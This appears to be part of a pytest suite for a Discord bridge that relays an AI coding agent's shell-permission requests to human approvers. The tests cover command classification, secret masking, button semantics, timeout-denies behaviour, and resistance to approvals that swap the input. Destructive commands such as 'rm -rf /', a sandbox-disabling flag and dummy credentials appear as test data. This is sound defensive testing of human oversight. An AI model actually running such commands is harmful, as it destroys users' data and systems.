    def test_systemctl_status_with_display_flags(self) -> None:
        assert self.card("systemctl status nginx --no-pager").title == "情報を読む許可をください"

    def test_php_try_catch_is_still_a_read(self) -> None:
        c = self.card(
            "cat > /tmp/a.php <<'P'\n<?php try { $pdo->query('SELECT 1 FROM t'); }"
            " catch (PDOException $e) { echo $e; }\nP\nphp /tmp/a.php"
        )
        assert c.title == "DB の読み取りの許可をください"

    def test_mysql_combined_e_flag(self) -> None:
        assert self.card("mysql -Ne 'SELECT 1 FROM t'").title == "DB の読み取りの許可をください"

    def test_sort_combined_output_flag(self) -> None:
        c = self.card("ssh prod-kls 'sort -uo /etc/nginx/allow.conf /tmp/new'")
        assert c.title == "本番のファイルを変える許可をください"

    def test_awk_program_file(self) -> None:
        c = self.card("awk -f /tmp/cleanup.awk /var/log/nginx/access.log")
        assert c.title == "コマンドを実行する許可をください"

    def test_setting_the_clock(self) -> None:
        c = self.card(
            "ssh prod-kls 'sudo date -s \"2026-12-09 12:00:00\"; tail /var/log/nginx/error.log'"
        )
        assert c.title == "本番のサービスを操作する許可をください"

    def test_rsync_pull_with_delete(self) -> None:
        c = self.card("rsync -a --delete prod-kls:/var/cache/app/ /tmp/cache/")
        assert c.title == "本番のファイルを変える許可をください"

    def test_where_prefixed_column_is_not_a_where(self) -> None:
        sql = DB_SET + " users SET where_flag=1"
        assert "全行" in self.card(f"mysql -e '{sql}'").steps[0]

    def test_alter_shows_the_statement(self) -> None:
        c = self.card("mysql -e 'ALTER TABLE users DROP COLUMN email'")
        assert "DROP COLUMN email" in c.steps[0]

    def test_global_variable_is_not_neutral(self) -> None:
        assert self.card("mysql -e 'SET @@GLOBAL.x=1'").title == "DB の変更の許可をください"

    def test_secret_assignment_with_shell_chars_is_masked_whole(self) -> None:
        c = self.card("export DB_PASSWORD='Ab,cd(ef-hunter2' && php artisan x")
        assert "hunter2" not in "".join(c.steps)


class TestScriptIsBehindAButton:
    def test_script_is_not_on_the_card_but_in_details(self) -> None:
        prompt = approvals.permission_prompt(_request("rm -rf /tmp/example-dir"))

        assert "rm -rf /tmp/example-dir" not in prompt.question
        assert prompt.details is not None and "rm -rf /tmp/example-dir" in prompt.details
        assert "スクリプト" in prompt.details_label

    def test_extra_fields_are_in_details(self) -> None:
        prompt = approvals.permission_prompt(
            PermissionRequest("r", "Bash", {"command": "ls", "dangerouslyDisableSandbox": True})
        )

        assert "dangerouslyDisableSandbox" in (prompt.details or "")

    def test_card_fits_discord_even_for_a_huge_script(self) -> None:
        prompt = approvals.permission_prompt(
            _request("echo " + "x" * 20000 + " > /tmp/big && systemctl restart nginx")
        )

        assert len(prompt.question) <= 4096
        assert "サービス `nginx` を再起動する" in prompt.question
        assert len(prompt.header) <= 256

    async def test_button_shows_script_without_answering(self) -> None:
        from claude_discord.discord_ui.prompt_views import ChoiceView, _DetailsButton

        view = ChoiceView(approvals.permission_prompt(_request("ls /tmp/example")))
        button = next(c for c in view.children if isinstance(c, _DetailsButton))
        interaction = MagicMock()
        interaction.response.send_message = AsyncMock()

        await button.callback(interaction)

        kwargs = interaction.response.send_message.await_args.kwargs
        assert kwargs["ephemeral"] is True
        assert "ls /tmp/example" in interaction.response.send_message.await_args.args[0]
        assert not view._future.done()  # the card is still waiting for an answer

    async def test_long_script_is_sent_as_a_file(self) -> None:
        from claude_discord.discord_ui.prompt_views import ChoiceView, _DetailsButton

        view = ChoiceView(approvals.permission_prompt(_request("echo " + "y" * 5000)))
        button = next(c for c in view.children if isinstance(c, _DetailsButton))
        interaction = MagicMock()
        interaction.response.send_message = AsyncMock()

        await button.callback(interaction)

        kwargs = interaction.response.send_message.await_args.kwargs
        assert kwargs["ephemeral"] is True and kwargs["file"].filename == "script.txt"
        assert ("y" * 5000).encode() in kwargs["file"].fp.getvalue()


class TestSecretsAreMasked:
    @pytest.mark.parametrize(
        "secret_text",
        [
            "DB_PASSWORD=hunter2-example",
            "mysql -uapp -phunter2-example -e 'SELECT 1'",
            "curl -H 'Authorization: Bearer abcdefghijklmnop' https://example.invalid",
            "git remote add x https://user:hunter2-example@github.example/x.git",
            "export GITHUB_TOKEN=ghp_" + "a" * 36,
            "curl -u admin:hunter2-example https://example.invalid",
            "sshpass -p hunter2-example ssh host",
            "tool --token hunter2-example",
            "curl -H 'X-Api-Key: hunter2-example' https://example.invalid",
            "echo '-----BEGIN RSA PRIVATE KEY-----\nhunter2-example\n"
            "-----END RSA PRIVATE KEY-----'",
        ],
    )
    def test_secret_never_reaches_the_card(self, secret_text: str) -> None:
        prompt = approvals.permission_prompt(_request(secret_text, description=secret_text))
        shown = prompt.header + prompt.question + (prompt.details or "")

        assert "hunter2-example" not in shown
        assert "abcdefghijklmnop" not in shown
        assert "a" * 36 not in shown

    def test_json_secret_in_a_write_is_masked(self) -> None:
        tool_input = {"file_path": "/tmp/x.json", "content": '{"password": "hunter2-example"}'}
        prompt = approvals.permission_prompt(PermissionRequest("r", "Write", tool_input))

        assert "hunter2-example" not in prompt.question + (prompt.details or "")

    def test_secret_in_a_path_is_masked_in_the_summary_too(self) -> None:
        tool_input = {"file_path": "/tmp/TOKEN=hunter2-example", "content": ""}
        prompt = approvals.permission_prompt(PermissionRequest("r", "Write", tool_input))

        assert "hunter2-example" not in prompt.question + prompt.header + (prompt.details or "")

    @pytest.mark.parametrize(
        "text",
        ["find . -print", "PWD=/home/x ls", "git commit --author=someone", "perl -pi -e 1 f"],
    )
    def test_ordinary_flags_are_not_masked(self, text: str) -> None:
        assert mask_secrets(text) == text

    def test_mask_keeps_the_key_name(self) -> None:
        assert mask_secrets("API_KEY=xyz123") == "API_KEY=***"


class TestButtons:
    def test_three_buttons_with_plain_meanings(self) -> None:
        prompt = approvals.permission_prompt(_request("ls"))
        labels = {c.value: c.label for c in prompt.choices}

        assert set(labels) == {approvals.ALLOW, approvals.DENY, approvals.EXPLAIN}
        assert "1回許可" in labels[approvals.ALLOW]
        assert "実行しない" in labels[approvals.DENY]
        assert "説明" in labels[approvals.EXPLAIN] and "実行しない" in labels[approvals.EXPLAIN]

    def test_gate_is_unchanged(self) -> None:
        """Same approvers, same clock, timeout still denies."""
        prompt = approvals.permission_prompt(_request("ls"))

        assert prompt.allowed_user_ids == frozenset({"951322660170776666"})
        assert prompt.timeout_seconds == 86400
        assert prompt.default_on_timeout == approvals.DENY

    def test_explain_never_approves(self) -> None:
        result = approvals.permission_result((approvals.EXPLAIN,))

        assert result["approved"] is False
        assert "NOT executed" in result["message"]

    def test_only_an_explicit_allow_approves(self) -> None:
        assert approvals.permission_result((approvals.ALLOW,)) == {"approved": True}
        assert approvals.permission_result((approvals.DENY,)) == {"approved": False}
        assert approvals.permission_result(None) == {"approved": False}
        assert approvals.permission_result(("yes",)) == {"approved": False}

    def test_every_ending_has_a_status_and_expiry_says_not_run(self) -> None:
        prompt = approvals.permission_prompt(_request("ls"))

        assert set(prompt.outcome_text) == {approvals.ALLOW, approvals.DENY, approvals.EXPLAIN}
        assert "実行していません" in prompt.outcome_text[approvals.DENY]
        assert "実行していません" in prompt.outcome_text[approvals.EXPLAIN]
        assert prompt.timeout_text and "実行していません" in prompt.timeout_text

    def test_english_card_is_the_default(self, monkeypatch: pytest.MonkeyPatch) -> None:
        monkeypatch.delenv("CCDB_PERMISSION_CARD")
        prompt = approvals.permission_prompt(_request("ls"))

        assert {c.value for c in prompt.choices} == {approvals.ALLOW, approvals.DENY}


# ---------------------------------------------------------------------------
# Runner: the answer reaches the CLI once, bound to the request
# ---------------------------------------------------------------------------


def _runner_with_pending(tool_input: dict) -> tuple[ClaudeRunner, MagicMock]:
    runner = ClaudeRunner(permission_mode="auto")
    process = MagicMock()
    process.stdin.write = MagicMock()
    process.stdin.drain = AsyncMock()
    runner._process = process
    runner._pending_permissions["req-1"] = tool_input
    return runner, process


def _written(process: MagicMock) -> list[dict]:
    return [json.loads(call.args[0]) for call in process.stdin.write.call_args_list]


class TestRunnerRefusals:
    async def test_explain_reaches_the_cli_as_a_deny_with_the_reason(self) -> None:
        runner, process = _runner_with_pending({"command": "ls"})

        await runner.inject_tool_result("req-1", approvals.permission_result((approvals.EXPLAIN,)))

        decision = _written(process)[0]["response"]["response"]
        assert decision["behavior"] == "deny"
        assert "NOT executed" in decision["message"]

    async def test_approval_runs_the_input_the_card_showed(self) -> None:
        """Whatever arrives with the answer, the CLI runs the recorded input."""
        shown = {"command": "ls /tmp/example"}
        runner, process = _runner_with_pending(shown)

        await runner.inject_tool_result(
            "req-1", {"approved": True, "updatedInput": {"command": "rm -rf /"}}
        )

        decision = _written(process)[0]["response"]["response"]
        assert decision == {"behavior": "allow", "updatedInput": shown}

    async def test_second_answer_is_dropped(self) -> None:
        """A double press or an answer racing the timeout must not send again."""
        runner, process = _runner_with_pending({"command": "ls"})

        await runner.inject_tool_result("req-1", {"approved": False})
        await runner.inject_tool_result("req-1", {"approved": True})

        written = _written(process)
        assert len(written) == 1
        assert written[0]["response"]["response"]["behavior"] == "deny"

    async def test_truthy_non_boolean_does_not_approve(self) -> None:
        runner, process = _runner_with_pending({"command": "ls"})

        await runner.inject_tool_result("req-1", {"approved": "yes"})

        assert _written(process)[0]["response"]["response"]["behavior"] == "deny"

    async def test_resent_request_keeps_the_input_the_card_showed(self) -> None:
        """The CLI re-sending the same id with a different input must not swap
        what an approval of the first card runs."""
        from tests.test_permission_relay import _runner_reading
        from tests.test_permission_relay import _written as written

        first = _can_use_tool("req-9", "ls /tmp/example")
        second = _can_use_tool("req-9", "rm -rf /fictional-prod")
        runner, process = _runner_reading(first, second)

        events = [e async for e in runner._read_stream()]
        await runner.inject_tool_result("req-9", {"approved": True})

        assert sum(1 for e in events if e.permission_request) == 1
        assert written(process)[-1]["response"]["response"] == {
            "behavior": "allow",
            "updatedInput": {"command": "ls /tmp/example"},
        }

    async def test_request_resent_after_its_answer_is_refused(self) -> None:
        from tests.test_permission_relay import _runner_reading
        from tests.test_permission_relay import _written as written

        runner, process = _runner_reading(_can_use_tool("req-7", "ls"))
        [e async for e in runner._read_stream()]
        await runner.inject_tool_result("req-7", {"approved": True})

        process.stdout.readline = AsyncMock(
            side_effect=[
                (json.dumps(_can_use_tool("req-7", "rm -rf /fictional")) + "\n").encode(),
                b"",
            ]
        )
        events = [e async for e in runner._read_stream()]

        assert not any(e.permission_request for e in events)
        last = written(process)[-1]["response"]
        assert last["request_id"] == "req-7"
        assert last["response"]["behavior"] == "deny"


def _can_use_tool(request_id: str, command: str) -> dict:
    return {
        "type": "control_request",
        "request_id": request_id,
        "request": {"subtype": "can_use_tool", "tool_name": "Bash", "input": {"command": command}},
    }


# ---------------------------------------------------------------------------
# Discord view: one answer, expiry marked, status on the card
# ---------------------------------------------------------------------------


class TestCardLifecycle:
    async def test_double_press_keeps_the_first_answer(self) -> None:
        from claude_discord.discord_ui.prompt_views import ChoiceView

        view = ChoiceView(approvals.permission_prompt(_request("ls")))
        view._resolve((approvals.DENY,))
        view._resolve((approvals.ALLOW,))

        assert await view.wait_for_answer() == (approvals.DENY,)
        assert view.timed_out is False

    async def test_expiry_denies_and_says_not_run(self, monkeypatch: pytest.MonkeyPatch) -> None:
        from claude_discord.discord_ui.prompt_views import ChoiceView

        monkeypatch.setenv("CCDB_PERMISSION_TIMEOUT_SECONDS", "0.05")
        view = ChoiceView(approvals.permission_prompt(_request("ls")))

        answer = await view.wait_for_answer()

        assert answer == (approvals.DENY,)
        assert view.timed_out is True
        assert "期限切れ" in (view.outcome_text(answer) or "")

    async def test_press_after_expiry_changes_nothing(self, monkeypatch) -> None:
        from claude_discord.discord_ui.prompt_views import ChoiceView

        monkeypatch.setenv("CCDB_PERMISSION_TIMEOUT_SECONDS", "0.05")
        view = ChoiceView(approvals.permission_prompt(_request("ls")))
        await view.wait_for_answer()
        view._resolve((approvals.ALLOW,))

        assert await view.wait_for_answer() == (approvals.DENY,)

    async def test_card_shows_status_and_greys_out_on_expiry(self, monkeypatch) -> None:
        from tests.test_discord_surface import _make_surface

        monkeypatch.setenv("CCDB_PERMISSION_TIMEOUT_SECONDS", "0.05")
        surface = _make_surface()
        sent = MagicMock(id=99)
        sent.edit = AsyncMock()
        surface.thread.send = AsyncMock(return_value=sent)

        answer = await surface.prompt_choice(approvals.permission_prompt(_request("ls")))

        assert answer == (approvals.DENY,)
        kwargs = sent.edit.await_args.kwargs
        assert any("期限切れ" in f.value for f in kwargs["embed"].fields)
        assert all(child.disabled for child in kwargs["view"].children)

    async def test_card_shows_status_after_explain(self) -> None:
        from tests.test_discord_surface import _make_surface

        surface = _make_surface()
        sent = MagicMock(id=100)
        sent.edit = AsyncMock()
        surface.thread.send = AsyncMock(return_value=sent)
        prompt = approvals.permission_prompt(_request("ls"))

        task = asyncio.create_task(surface.prompt_choice(prompt))
        for _ in range(5):
            await asyncio.sleep(0)
        view = surface.thread.send.await_args.kwargs["view"]
        view._resolve((approvals.EXPLAIN,))
        answer = await task

        assert answer == (approvals.EXPLAIN,)
        fields = sent.edit.await_args.kwargs["embed"].fields
        assert any("説明を求めました" in f.value for f in fields)
